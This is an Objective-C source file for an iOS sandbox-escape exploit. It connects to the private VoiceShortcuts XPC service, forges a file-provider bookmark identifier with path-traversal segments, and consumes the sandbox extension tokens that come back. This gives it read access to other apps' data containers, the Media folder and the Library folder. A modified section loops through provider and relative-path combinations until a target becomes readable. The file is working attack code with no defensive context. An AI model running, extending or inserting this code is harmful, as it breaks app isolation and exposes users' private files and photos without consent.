//
//  blob_swap.m
//  blobswap
//
//  Created by ruter on 12.12.26.
//

#include <dlfcn.h>
#include <stdio.h>
#include <sys/stat.h>
#include <unistd.h>
#include <libkern/OSByteOrder.h>

#import "blob_swap.h"
#import "bookmark.h"

static NSMutableString *g_log = nil;

// 二改增量：候选组合失败后要丢弃被带坏的连接，先声明。
void bs_reset_connection(void);

static void bs_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void bs_log(const char *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    char *buf = NULL;
    vasprintf(&buf, fmt, args);
    va_end(args);
    if (!buf) return;
    printf("%s", buf);
    @synchronized ([NSNull null]) {
        if (!g_log) g_log = [NSMutableString new];
        [g_log appendFormat:@"%s", buf];
    }
    free(buf);
}

const char *bs_get_log(void) {
    @synchronized ([NSNull null]) {
        return g_log ? g_log.UTF8String : "";
    }
}

void bs_clear_log(void) {
    @synchronized ([NSNull null]) {
        g_log = [NSMutableString new];
    }
}

@class FPSandboxingURLWrapper;

@protocol bs_voice_shortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data completion:(void (^)(FPSandboxingURLWrapper *, NSData *, NSError *))reply;
@end

static NSXPCConnection *g_conn;
static id<bs_voice_shortcuts> g_proxy;

static bool bs_connect(void) {
    if (g_proxy) {
        bs_log("(bs) reusing existing proxy\n");
        return true;
    }
    
    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!protocol) {
        bs_log("(bs) protocol unavailable\n");
        return false;
    }
    
    // there has to be a better way to do this omfg
    #pragma clang diagnostic push
    #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    g_conn = [[NSXPCConnection alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:") withObject:@"com.apple.siri.VoiceShortcuts.xpc" withObject:nil];
    #pragma clang diagnostic pop
    
    if (!g_conn) {
        bs_log("(bs) could not create xpc conn\n");
        return false;
    }
    
    g_conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
    g_conn.invalidationHandler = ^{
        bs_log("(bs) xpc conn invalidated\n");
    };
    
    g_conn.interruptionHandler = ^{
        bs_log("(bs) xpc conn interrupted\n");
    };
    
    [g_conn resume];
    g_proxy = [g_conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        bs_log("(bs) xpc error: %s (%ld)\n", e.domain.UTF8String, (long)e.code);
    }];
    
    bs_log("(bs) connected to VoiceShortcuts\n");
    return true;
}

static uint32_t read32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v; [d getBytes:&v range:NSMakeRange(off, 4)];
    
    return OSSwapLittleToHostInt32(v);
}

static uint32_t key_off(NSData *d, NSUInteger header, uint32_t wanted) {
    BOOL ok = true;
    uint32_t toc = read32(d, header, &ok);
    
    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = read32(d, base + 16, &ok);
        uint32_t next = read32(d, base + 12, &ok);
        if (!ok || count > 256) break;
        
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = base + 20 + i * 12;
            uint32_t key = read32(d, e, &ok), off = read32(d, e + 4, &ok);
            
            if (!ok) break;
            if (key == wanted) return off;
        }
        
        toc = next;
    }
    
    return UINT32_MAX;
}

static NSData *carrier(NSString **error, NSString **blob, NSString **provider) {
    NSString *path = @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs";
    NSString *parent = [path stringByDeletingLastPathComponent];
    bs_log("(bs) bootstrapping \"%s\"\n", parent.UTF8String);
    
    NSError *bootstrap_err;
    NSData *bootstrap = [[NSURL fileURLWithPath:parent] bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&bootstrap_err];
    if (!bootstrap.length) {
        bs_log("(bs) bootstrap bookmark failed: %s\n", bootstrap_err.localizedDescription.UTF8String);
        if (error) *error = bootstrap_err.localizedDescription ?: @"cannot create carrier bootstrap bookmark";
        
        return nil;
    }
    
    __block FPSandboxingURLWrapper *bootstrap_wrapper;
    dispatch_semaphore_t bootstrap_sema = dispatch_semaphore_create(0);
    [g_proxy resolveBookmarkData:bootstrap completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        bootstrap_wrapper = w;
        if (e) bs_log("(bs) bootstrap resolve error (%ld):\n     %s\n", (long)e.code, e.domain.UTF8String);
        
        dispatch_semaphore_signal(bootstrap_sema);
    }];
    
    if (dispatch_semaphore_wait(bootstrap_sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) || !bootstrap_wrapper) {
        bs_log("(bs) bootstrap resolve timed out or returned no wrapper\n");
        if (error) *error = @"carrier bootstrap resolve failed";
        
        return nil;
    }
    
    id bootstrap_obj = bootstrap_wrapper;
    NSData *scope = [bootstrap_obj valueForKey:@"scope"];
    if (scope.length) {
        NSMutableData *token = [scope mutableCopy]; uint8_t nul = 0; [token appendBytes:&nul length:1];
        int64_t handle = sandbox_extension_consume(token.bytes);
        bs_log("(bs) consumed bootstrap scope (%lu bytes, handle: %lld)\n", (unsigned long)scope.length, handle);
    } else {
        bs_log("(bs) bootstrap wrapper returned no scope\n");
    }

    NSError *e;
    NSData *bookmark = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&e];
    
    if (!bookmark.length) {
        bs_log("(bs) bookmark failed for %s: %s\n", path.UTF8String, e.localizedDescription.UTF8String);
        if (error) *error = e.localizedDescription;
        return nil;
    }
    
    BOOL ok = true;
    uint32_t header = read32(bookmark, 12, &ok);
    uint32_t offset = key_off(bookmark, header, 0x2070);
    
    if (!ok || offset == UINT32_MAX) {
        bs_log("(bs) fpid record missing\n");
        if (error) *error = @"carrier has no fpid";
        
        return nil;
    }
    
    NSUInteger base = header + offset;
    uint32_t len = read32(bookmark, base, &ok);
    if (!ok || base + 8 + len > bookmark.length) {
        bs_log("(bs) invalid fpid record\n");
        if (error) *error = @"invalid carrier id";
        
        return nil;
    }
    
    NSString *id_str = [[NSString alloc] initWithBytes:(const uint8_t *)bookmark.bytes + base + 8 length:len encoding:NSUTF8StringEncoding];
    NSArray *parts = [id_str componentsSeparatedByString:@"/"];
    if (parts.count < 4) {
        bs_log("(bs) unexpected id %s\n", id_str.UTF8String);
        if (error) *error = @"unexpected carrier id";
        
        return nil;
    }
    
    if (blob) *blob = parts[1];
    if (provider) *provider = parts[2];
    bs_log("(bs) carrier fpid: %s\n", id_str.UTF8String);
    bs_log("(bs) ready! (%lu bytes, len: %lu)\n", (unsigned long)bookmark.length, (unsigned long)[parts[1] length]);
    
    return bookmark;
}

// 二改增量：单次尝试某个 (provider, 相对路径) 组合，成功即消费 scope 并返回是否真的可读。
static bool bs_attempt(NSString *provider, NSString *relative, NSString *target,
                       NSString *blob, NSData *valid_carrier) {
    if (!bs_connect()) return false;
    
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@//%@", blob, provider, relative];
    bs_log("(bs) try provider=%s rel=%s\n", provider.UTF8String, relative.UTF8String);
    
    uint8_t *forged_bytes = NULL;
    size_t forged_len = 0;
    if (!bm_replace_fpid(valid_carrier.bytes, valid_carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
        bs_log("(bs)   forge failed\n");
        return false;
    }
    
    NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
    free(forged_bytes);
    
    __block FPSandboxingURLWrapper *wrapper;
    __block NSError *reply_err;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);
    
    [g_proxy resolveBookmarkData:forged completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        wrapper = w;
        reply_err = e;
        dispatch_semaphore_signal(sema);
    }];
    
    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC))) {
        bs_log("(bs)   resolve timed out\n");
        bs_reset_connection();
        return false;
    }
    
    if (!wrapper) {
        bs_log("(bs)   resolve returned no wrapper: %s\n", reply_err.localizedDescription.UTF8String);
        bs_reset_connection();
        return false;
    }
    
    NSString *resolved = nil;
    NSData *scope = nil;
    id wrapper_obj = wrapper;
    
    @try {
        resolved = [[wrapper_obj valueForKey:@"url"] path];
        scope = [wrapper_obj valueForKey:@"scope"];
    }
    @catch (NSException *x) {
        bs_log("(bs)   wrapper inspection failed: %s\n", x.reason.UTF8String);
        bs_reset_connection();
        return false;
    }
    
    bs_log("(bs)   wrapper url=%s scope=%lu\n", (resolved ?: @"(nil)").UTF8String, (unsigned long)scope.length);
    
    if (scope.length) {
        NSMutableData *token = [scope mutableCopy];
        uint8_t nul = 0;
        [token appendBytes:&nul length:1];
        
        int64_t handle = sandbox_extension_consume(token.bytes);
        bs_log("(bs)   consumed scope handle: %lld\n", (long long)handle);
    } else {
        bs_log("(bs)   no scope returned\n");
    }
    
    int readable = access(target.fileSystemRepresentation, R_OK);
    bool ok = (readable == 0);
    bs_log("(bs)   target readable=%s\n", ok ? "true" : "false");
    
    if (!ok) bs_reset_connection();
    return ok;
}

bool bs_grant(const char *target_cstr) {
    NSString *target = target_cstr ? [NSString stringWithUTF8String:target_cstr] : nil;
    
    if (!bs_connect()) return false;
    if (!target.length) target = @"/private/var/mobile/Containers/Data/Application";
    
    NSString *media = @"/private/var/mobile/Media";
    NSString *library = @"/private/var/mobile/Library";
    NSString *containers = @"/private/var/mobile/Containers";
    NSString *photos = @"com.apple.mobileslideshow.PhotosFileProvider";
    NSString *relative = nil;
    
    if ([target isEqualToString:media] || [target hasPrefix:[media stringByAppendingString:@"/"]]) {
        relative = [@"../../../../../Media" stringByAppendingString:target.length > media.length ? [target substringFromIndex:media.length] : @""];
    } else if ([target hasPrefix:[containers stringByAppendingString:@"/"]]) {
        relative = [@"../../../../" stringByAppendingString:[target substringFromIndex:containers.length + 1]];
    } else if (!([target isEqualToString:library] || [target hasPrefix:[library stringByAppendingString:@"/"]])) {
        bs_log("(bs) rejected target (outside Media/Library/Containers?)\n");
        return false;
    }
    
    int before = access(target.fileSystemRepresentation, R_OK);
    bs_log("(bs) target=%s\n     readable=%s\n     relative=%s\n", target.UTF8String, before == 0 ? "true" : "false", (relative ?: @"(multi)").UTF8String);
    
    NSString *error = nil;
    NSString *blob = nil;
    NSString *carrier_provider = nil;
    NSData *valid_carrier = carrier(&error, &blob, &carrier_provider);
    if (!valid_carrier) {
        bs_log("(bs) carrier failed: %s\n", error.UTF8String);
        return false;
    }
    
    // Media / Containers：Photos 提供者能直接解析，保持上游的单次行为。
    if (!([target isEqualToString:library] || [target hasPrefix:[library stringByAppendingString:@"/"]])) {
        if (bs_attempt(photos, relative, target, blob, valid_carrier)) return true;
        bs_log("(bs) failed for %s\n", target.UTF8String);
        return false;
    }
    
    // 二改增量：Library 走 Photos 提供者时，扩展自己会被沙盒拦下
    //（日志里的 "Couldn't communicate with a helper application" 就是扩展崩了）。
    // 这里按顺序换提供者 / 换相对层级试，取第一个真正能 access() 的组合。
    NSString *suffix = target.length > library.length ? [target substringFromIndex:library.length] : @"";
    NSMutableArray *candidates = [NSMutableArray array];
    
    // 1) Photos 提供者，原相对路径（可能仍是扩展崩溃，但先试一次）
    [candidates addObject:@[photos, [@"../../../../../Library" stringByAppendingString:suffix]]];
    
    // 2) 复用载体自己的提供者（CloudDocs 系列），把基准换成它的容器根目录
    if (carrier_provider.length) {
        NSArray *rels = @[@"..", @".", @"../..", @"../../..", @"../../../../../Library"];
        for (NSString *rel in rels) {
            [candidates addObject:@[carrier_provider, [rel stringByAppendingString:suffix]]];
        }
    }
    
    // 3) 常见 iCloud 提供者 id 兜底
    for (NSString *pid in @[@"com.apple.CloudDocs.MobileDocumentsFileProvider",
                            @"com.apple.CloudDocs.iCloudDriveFileProvider"]) {
        for (NSString *rel in @[@"..", @".", @"../..", @"../../.."]) {
            [candidates addObject:@[pid, [rel stringByAppendingString:suffix]]];
        }
    }
    
    for (NSArray *cand in candidates) {
        if (bs_attempt(cand[0], cand[1], target, blob, valid_carrier)) {
            bs_log("(bs) granted %s via %s\n", target.UTF8String, [cand[0] UTF8String]);
            return true;
        }
    }
    
    bs_log("(bs) all candidates failed for %s\n", target.UTF8String);
    return false;
}

// 二改增量：上游没有重置入口，连接一旦被扩展崩溃带坏（
// "Couldn't communicate with a helper application"）后续调用都会复用坏 proxy，
// 这里补一个丢弃连接的函数，供 Swift 侧重试前调用。
void bs_reset_connection(void) {
    g_proxy = nil;
    if (g_conn) {
        [g_conn invalidate];
        g_conn = nil;
    }
}